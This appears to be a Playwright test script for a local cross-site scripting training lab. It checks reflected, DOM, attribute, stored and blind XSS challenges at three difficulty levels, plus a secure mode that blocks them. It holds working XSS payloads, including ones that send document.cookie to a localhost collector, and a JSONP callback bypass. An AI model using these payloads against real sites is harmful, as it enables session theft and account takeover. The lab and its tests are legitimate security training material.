const assert = require("node:assert/strict");
const { chromium } = require(require.resolve("playwright", { paths: ["/bot"] }));

const appUrl = `http://localhost:${process.env.APP_PORT || 8080}`;
const collectorUrl = `http://localhost:${process.env.COLLECTOR_PORT || 9000}`;
const intervalMs = Math.max(5, Number(process.env.BOT_INTERVAL || 30)) * 1000;
const callbackOrigin = `http://localhost:${process.env.COLLECTOR_PORT || 9000}/c?cookie=`;
const cookieFetch = `fetch('${callbackOrigin}'+encodeURIComponent(document.cookie))`;

const reflectedPayloads = {
  low: "<img src=x onerror=alert(1)>",
  medium: "<ScRiPt>alert(1)</ScRiPt>",
  high: "\\';alert(1)//"
};
const storedPayloads = {
  low: `<script>${cookieFetch}</script>`,
  medium: `<svg onload="${cookieFetch}"></svg>`,
  high: `<img src=x ONERROR="${cookieFetch}">`
};
const attributePayloads = {
  low: "\"><img src=x onerror=alert(1)>",
  medium: "\" autofocus onfocus=\"alert(1)\" x=\"",
  high: "JaVaScRiPt:alert(1)"
};
const blindPayloads = {
  low: { name: "Learner", email: "learner@example.test", message: storedPayloads.low },
  medium: { name: storedPayloads.medium, email: "learner@example.test", message: "Encoded message" },
  high: {
    name: "Learner",
    email: `<script src="/api/jsonp?callback=fetch('http://localhost:${process.env.COLLECTOR_PORT || 9000}/c?cookie='%2BencodeURIComponent(document.cookie))%2F%2F"></script>`,
    message: "Encoded message"
  }
};

function flagFor(moduleName, level) {
  const crypto = require("node:crypto");
  const digest = crypto.createHmac("sha256", process.env.LAB_SECRET)
    .update(`${moduleName}:${level}`).digest("hex").slice(0, 8);
  return `FLAG{${moduleName}-${level}-${digest}}`;
}

async function newContext(browser, moduleName, level) {
  const context = await browser.newContext();
  await context.addCookies([{
    name: "admin_flag",
    value: flagFor(moduleName, level),
    domain: "localhost",
    path: "/",
    httpOnly: false,
    sameSite: "Lax"
  }]);
  return context;
}

function watchDialogs(page) {
  page.on("dialog", (dialog) => dialog.accept());
}

async function assertDetector(page, moduleName, level, action) {
  const solved = page.waitForResponse(
    (response) => response.url().endsWith("/api/solve"),
    { timeout: 5000 }
  );
  await action();
  const response = await solved;
  assert.equal(response.status(), 200, `${moduleName}/${level} detector status`);
  const result = await response.json();
  assert.equal(result.module, moduleName);
  assert.equal(result.level, level);
  assert.match(result.flag, new RegExp(`^FLAG\\{${moduleName}-${level}-[a-f0-9]{8}\\}$`));
}

async function setProfile(context, values) {
  await context.request.post(`${appUrl}/attribute/profile`, { form: values });
}

async function makeTicket(context, fields) {
  await context.request.post(`${appUrl}/blind/contact`, { form: fields });
  const response = await context.request.get(`${appUrl}/internal/bot/tickets`, {
    headers: { "x-lab-token": internalToken() }
  });
  return response.ok() ? (await response.json()).at(-1).id : null;
}

async function resetLab(context) {
  const response = await context.request.post(`${appUrl}/api/reset`);
  assert.equal(response.status(), 200);
}

function internalToken() {
  return require("node:crypto").createHmac("sha256", process.env.LAB_SECRET)
    .update("bot-internal").digest("hex");
}

async function runPracticeChallenges(browser) {
  for (const level of ["low", "medium", "high"]) {
    const context = await newContext(browser, "reflected", level);
    const page = await context.newPage();
    watchDialogs(page);
    try {
      await assertDetector(page, "reflected", level, () =>
        page.goto(`${appUrl}/reflected/search?${new URLSearchParams({ level, q: reflectedPayloads[level] })}`));
    } finally {
      await context.close();
    }
  }

  const domCases = [
    ["low", async (page) => page.goto(`${appUrl}/dom?level=low#${encodeURIComponent("<img src=x onerror=alert(1)>")}`)],
    ["medium", async (page) => {
      await page.goto(`${appUrl}/dom?level=medium&next=javascript%3Aalert(1)`);
      await page.locator("#back-link").click();
    }],
    ["high", async (page) => {
      const payload = "<img src=x onerror=alert(1)>";
      await page.goto(`${collectorUrl}/attacker/?payload=${encodeURIComponent(payload)}`);
    }]
  ];
  for (const [level, action] of domCases) {
    const context = await newContext(browser, "dom", level);
    const page = await context.newPage();
    watchDialogs(page);
    try {
      await assertDetector(page, "dom", level, () => action(page));
    } finally {
      await context.close();
    }
  }

  for (const level of ["low", "medium", "high"]) {
    const context = await newContext(browser, "attribute", level);
    const page = await context.newPage();
    watchDialogs(page);
    try {
      const values = level === "high"
        ? { display_name: "Profile", website: attributePayloads.high }
        : { display_name: attributePayloads[level], website: "https://example.test" };
      await setProfile(context, values);
      await assertDetector(page, "attribute", level, async () => {
        await page.goto(`${appUrl}/attribute?level=${level}`);
        if (level === "high") await page.locator("#profile-website").click();
        if (level === "medium") await page.locator("#display-name").focus();
      });
    } finally {
      await context.close();
    }
  }
}

async function runAdminChallenges(browser) {
  for (const level of ["low", "medium", "high"]) {
    let context = await newContext(browser, "stored", level);
    let page = await context.newPage();
    try {
      await resetLab(context);
      await context.request.post(`${appUrl}/stored/comments`, {
        form: { author: "Learner", body: storedPayloads[level] }
      });
      watchDialogs(page);
      const request = page.waitForRequest((candidate) =>
        candidate.url().includes(`localhost:${process.env.COLLECTOR_PORT || 9000}/c?`) &&
        candidate.url().includes(encodeURIComponent(flagFor("stored", level))), { timeout: 7000 });
      await page.goto(`${appUrl}/stored/comments?level=${level}`);
      await request;
    } finally {
      await context.close();
    }

    context = await newContext(browser, "blind", level);
    page = await context.newPage();
    try {
      await resetLab(context);
      await context.request.post(`${appUrl}/admin/login`, {
        form: { password: process.env.LAB_ADMIN_PASSWORD }
      });
      const ticketId = await makeTicket(context, blindPayloads[level]);
      assert.ok(ticketId, "ticket was created");
      watchDialogs(page);
      const request = page.waitForRequest((candidate) =>
        candidate.url().includes(`localhost:${process.env.COLLECTOR_PORT || 9000}/c?`) &&
        candidate.url().includes(encodeURIComponent(flagFor("blind", level))), { timeout: 7000 });
      await page.goto(`${appUrl}/admin/tickets/${ticketId}?level=${level}`);
      await request;
      await context.close();
    } catch (error) {
      await context.close();
      throw error;
    }
  }
}

async function assertHigherLevelFilters(browser) {
  async function noExecution(page, label, action) {
    let triggered = false;
    page.on("dialog", async (dialog) => {
      triggered = true;
      await dialog.dismiss();
    });
    page.on("request", (request) => {
      if (request.url().includes("/api/solve") || request.url().includes("/c?")) triggered = true;
    });
    await action();
    await page.waitForTimeout(150);
    assert.equal(triggered, false, `${label} should be stopped at the higher level`);
  }

  for (const level of ["medium", "high"]) {
    const context = await browser.newContext();
    const page = await context.newPage();
    try {
      await noExecution(page, `reflected low payload at ${level}`, () =>
        page.goto(`${appUrl}/reflected/search?${new URLSearchParams({
          level,
          q: "<script>alert(1)</script>"
        })}`));
    } finally {
      await context.close();
    }
  }
  {
    const context = await browser.newContext();
    const page = await context.newPage();
    try {
      await noExecution(page, "reflected medium payload at high", () =>
        page.goto(`${appUrl}/reflected/search?${new URLSearchParams({
          level: "high",
          q: reflectedPayloads.medium
        })}`));
    } finally {
      await context.close();
    }
  }

  for (const [payload, levels] of [
    [storedPayloads.low, ["medium", "high"]],
    [storedPayloads.medium, ["high"]]
  ]) {
    for (const level of levels) {
      const context = await browser.newContext();
      const page = await context.newPage();
      try {
        await resetLab(context);
        await context.request.post(`${appUrl}/stored/comments`, {
          form: { author: "Learner", body: payload }
        });
        await noExecution(page, `stored lower-level payload at ${level}`, () =>
          page.goto(`${appUrl}/stored/comments?level=${level}`));
      } finally {
        await context.close();
      }
    }
  }

  {
    const context = await browser.newContext();
    const page = await context.newPage();
    try {
      await noExecution(page, "DOM low payload at medium", () =>
        page.goto(`${appUrl}/dom?level=medium#${encodeURIComponent("<img src=x onerror=alert(1)>")}`));
    } finally {
      await context.close();
    }
  }
  {
    const context = await browser.newContext();
    const page = await context.newPage();
    try {
      await page.goto(`${appUrl}/dom?level=high&next=javascript%3Aalert(1)`);
      await noExecution(page, "DOM medium payload at high", () => page.locator("#back-link").click());
    } finally {
      await context.close();
    }
  }

  for (const [payload, levels] of [
    [attributePayloads.low, ["medium", "high"]],
    [attributePayloads.medium, ["high"]]
  ]) {
    for (const level of levels) {
      const context = await browser.newContext();
      const page = await context.newPage();
      try {
        await resetLab(context);
        await setProfile(context, { display_name: payload, website: "https://example.test" });
        await noExecution(page, `attribute lower-level payload at ${level}`, () =>
          page.goto(`${appUrl}/attribute?level=${level}`));
      } finally {
        await context.close();
      }
    }
  }

  for (const [payload, levels] of [
    [blindPayloads.low, ["medium", "high"]],
    [blindPayloads.medium, ["high"]]
  ]) {
    for (const level of levels) {
      const context = await browser.newContext();
      const page = await context.newPage();
      try {
        await resetLab(context);
        await context.request.post(`${appUrl}/blind/contact`, { form: payload });
        await context.request.post(`${appUrl}/admin/login`, {
          form: { password: process.env.LAB_ADMIN_PASSWORD }
        });
        const tickets = await (await context.request.get(`${appUrl}/internal/bot/tickets`, {
          headers: { "x-lab-token": internalToken() }
        })).json();
        await noExecution(page, `blind lower-level payload at ${level}`, () =>
          page.goto(`${appUrl}/admin/tickets/${tickets.at(-1).id}?level=${level}`));
      } finally {
        await context.close();
      }
    }
  }
}

async function assertSecureMode(browser) {
  for (const level of ["low", "medium", "high"]) {
    let context = await browser.newContext();
    let page = await context.newPage();
    let callbacks = [];
    let solved = [];
    page.on("request", (request) => { if (request.url().includes(`/api/solve`)) solved.push(request.url()); });
    page.on("request", (request) => { if (request.url().includes(`localhost:${process.env.COLLECTOR_PORT || 9000}/c?`)) callbacks.push(request.url()); });
    page.on("dialog", (dialog) => dialog.dismiss());
    try {
      const query = new URLSearchParams({ level, secure: "1", q: reflectedPayloads[level] });
      await page.goto(`${appUrl}/reflected/search?${query}`);
      await page.waitForTimeout(100);
      assert.equal(callbacks.length, 0, `secure reflected ${level}`);
      assert.equal(solved.length, 0, `secure reflected detector ${level}`);
    } finally {
      await context.close();
    }

    context = await browser.newContext();
    page = await context.newPage();
    callbacks = [];
    page.on("request", (request) => { if (request.url().includes(`localhost:${process.env.COLLECTOR_PORT || 9000}/c?`)) callbacks.push(request.url()); });
    page.on("dialog", (dialog) => dialog.dismiss());
    try {
      await resetLab(context);
      await context.request.post(`${appUrl}/stored/comments`, {
        form: { author: "Learner", body: storedPayloads[level] }
      });
      await page.goto(`${appUrl}/stored/comments?level=${level}&secure=1`);
      await page.waitForTimeout(100);
      assert.equal(callbacks.length, 0, `secure stored ${level}`);
    } finally {
      await context.close();
    }

    context = await browser.newContext();
    page = await context.newPage();
    callbacks = [];
    solved = [];
    page.on("request", (request) => { if (request.url().includes(`/api/solve`)) solved.push(request.url()); });
    page.on("request", (request) => { if (request.url().includes(`localhost:${process.env.COLLECTOR_PORT || 9000}/c?`)) callbacks.push(request.url()); });
    page.on("dialog", (dialog) => dialog.dismiss());
    try {
      const payload = "<img src=x onerror=alert(1)>";
      const url = level === "low"
        ? `${appUrl}/dom?level=low&secure=1#${encodeURIComponent(payload)}`
        : level === "medium"
          ? `${appUrl}/dom?level=medium&secure=1&next=javascript%3Aalert(1)`
          : `${collectorUrl}/attacker/?secure=1&payload=${encodeURIComponent(payload)}`;
      await page.goto(url);
      if (level === "medium") await page.locator("#back-link").click();
      await page.waitForTimeout(100);
      assert.equal(callbacks.length, 0, `secure DOM ${level}`);
      assert.equal(solved.length, 0, `secure DOM detector ${level}`);
    } finally {
      await context.close();
    }

    context = await browser.newContext();
    page = await context.newPage();
    callbacks = [];
    solved = [];
    page.on("request", (request) => { if (request.url().includes(`/api/solve`)) solved.push(request.url()); });
    page.on("request", (request) => { if (request.url().includes(`localhost:${process.env.COLLECTOR_PORT || 9000}/c?`)) callbacks.push(request.url()); });
    page.on("dialog", (dialog) => dialog.dismiss());
    try {
      await resetLab(context);
      await setProfile(context, level === "high"
        ? { display_name: "Profile", website: attributePayloads.high }
        : { display_name: attributePayloads[level], website: "https://example.test" });
      await page.goto(`${appUrl}/attribute?level=${level}&secure=1`);
      if (level === "high") await page.locator("#profile-website").click();
      if (level === "medium") await page.locator("#display-name").focus();
      await page.waitForTimeout(100);
      assert.equal(callbacks.length, 0, `secure attribute ${level}`);
      assert.equal(solved.length, 0, `secure attribute detector ${level}`);
    } finally {
      await context.close();
    }

    context = await browser.newContext();
    page = await context.newPage();
    callbacks = [];
    page.on("request", (request) => { if (request.url().includes(`localhost:${process.env.COLLECTOR_PORT || 9000}/c?`)) callbacks.push(request.url()); });
    page.on("dialog", (dialog) => dialog.dismiss());
    try {
      await resetLab(context);
      await context.request.post(`${appUrl}/blind/contact`, { form: blindPayloads[level] });
      const ids = await (await context.request.get(`${appUrl}/internal/bot/tickets`, {
        headers: { "x-lab-token": internalToken() }
      })).json();
      await context.request.post(`${appUrl}/admin/login`, {
        form: { password: process.env.LAB_ADMIN_PASSWORD }
      });
      await context.addCookies([{
        name: "admin_flag",
        value: flagFor("blind", level),
        domain: "localhost",
        path: "/",
        httpOnly: false,
        sameSite: "Lax"
      }]);
      const response = await page.goto(`${appUrl}/admin/tickets/${ids.at(-1).id}?level=${level}&secure=1`);
      const secureCookie = (await response.headersArray())
        .find((header) => header.name.toLowerCase() === "set-cookie" && header.value.startsWith("admin_flag="));
      assert.ok(secureCookie?.value.includes("HttpOnly"), "secure admin flag cookie should be HttpOnly");
      assert.ok(secureCookie.value.includes("SameSite=Strict"), "secure admin flag cookie should be SameSite=Strict");
      if (level === "high") {
        const jsonp = await context.request.get(`${appUrl}/api/jsonp?callback=alert(1)`);
        assert.equal(jsonp.status(), 404, "secure mode should disable JSONP");
      }
      await page.waitForTimeout(150);
      assert.equal(callbacks.length, 0, `secure blind ${level}`);
    } finally {
      await context.close();
    }
  }
}

async function assertBotIsolation(browser) {
  const page = await browser.newPage();
  let blocked = false;
  try {
    await page.goto("http://example.com", { timeout: 5000 });
  } catch {
    blocked = true;
  }
  await page.close();
  assert.equal(blocked, true, "external hostname should not resolve in the bot browser");
}

async function assertSettingsPersist(browser) {
  const context = await browser.newContext();
  const page = await context.newPage();
  try {
    await page.goto(`${appUrl}/`);
    const levelSaved = page.waitForNavigation({ waitUntil: "domcontentloaded" });
    await page.locator("#level-select").selectOption("high");
    await levelSaved;
    const secureSaved = page.waitForNavigation({ waitUntil: "domcontentloaded" });
    await page.locator("#secure-toggle").check();
    await secureSaved;
    await page.reload();
    assert.equal(await page.locator("#level-select").inputValue(), "high");
    assert.equal(await page.locator("#secure-toggle").isChecked(), true);
  } finally {
    await context.close();
  }
}

async function assertLiveBotCapture(context) {
  await resetLab(context);
  await context.request.post(`${appUrl}/stored/comments`, {
    form: {
      author: "Bot capture check",
      body: storedPayloads.low
    }
  });
  await context.request.post(`${appUrl}/api/report`, {
    data: { url: `${appUrl}/stored/comments?level=low` }
  });
  const deadline = Date.now() + intervalMs * 2 + 5000;
  while (Date.now() < deadline) {
    const response = await fetch(`${collectorUrl}/`);
    const dashboard = await response.text();
    if (dashboard.includes("FLAG%7Bstored-low-") || dashboard.includes("FLAG{stored-low-")) {
      await resetLab(context);
      return;
    }
    await new Promise((resolve) => setTimeout(resolve, 750));
  }
  throw new Error("Admin bot did not send the stored-XSS flag to the collector in time.");
}

async function assertResetSemantics(context) {
  const marker = "reset-check-marker";
  await context.request.post(`${appUrl}/stored/comments`, {
    form: { author: "Reset check", body: marker }
  });
  await context.request.post(`${appUrl}/blind/contact`, {
    form: { name: "Reset check", email: "reset@example.test", message: marker }
  });
  await context.request.post(`${appUrl}/attribute/profile`, {
    form: { display_name: marker, website: "https://example.test" }
  });
  await context.request.post(`${appUrl}/api/report`, {
    data: { url: `${appUrl}/stored/comments?level=low` }
  });
  await fetch(`${collectorUrl}/c?${marker}=1`);

  await resetLab(context);
  const token = internalToken();
  const headers = { "x-lab-token": token };
  const tickets = await (await context.request.get(`${appUrl}/internal/bot/tickets`, { headers })).json();
  const queue = await (await context.request.get(`${appUrl}/internal/bot/queue`, { headers })).json();
  const comments = await (await context.request.get(`${appUrl}/stored/comments`)).text();
  const profile = await (await context.request.get(`${appUrl}/attribute`)).text();
  const collector = await (await fetch(`${collectorUrl}/`)).text();
  assert.equal(tickets.length, 0, "reset should clear support tickets");
  assert.equal(queue.length, 0, "reset should clear the bot queue");
  assert.equal(comments.includes(marker), false, "reset should clear guestbook comments");
  assert.equal(profile.includes(marker), false, "reset should restore the seeded profile");
  assert.equal(collector.includes(marker), false, "reset should clear collector records");
}

async function main() {
  assert.ok(process.env.LAB_SECRET && process.env.LAB_SECRET.length >= 24, "LAB_SECRET must be set");
  assert.ok(process.env.LAB_ADMIN_PASSWORD, "LAB_ADMIN_PASSWORD must be set");
  const health = await fetch(`${appUrl}/health`);
  assert.equal(health.status, 200);
  const browser = await chromium.launch({
    headless: true,
    args: ["--host-resolver-rules=MAP * ~NOTFOUND, EXCLUDE localhost"]
  });
  try {
    await runPracticeChallenges(browser);
    await runAdminChallenges(browser);
    await assertHigherLevelFilters(browser);
    await assertSecureMode(browser);
    await assertSettingsPersist(browser);
    await assertBotIsolation(browser);
    const context = await browser.newContext();
    try {
      await assertResetSemantics(context);
      await assertLiveBotCapture(context);
    } finally {
      await context.close();
    }
    console.log("PASS: module payloads, all secure-mode levels, callback capture, and bot network isolation.");
  } finally {
    await browser.close();
  }
}

main().catch((error) => {
  console.error(error);
  process.exitCode = 1;
});
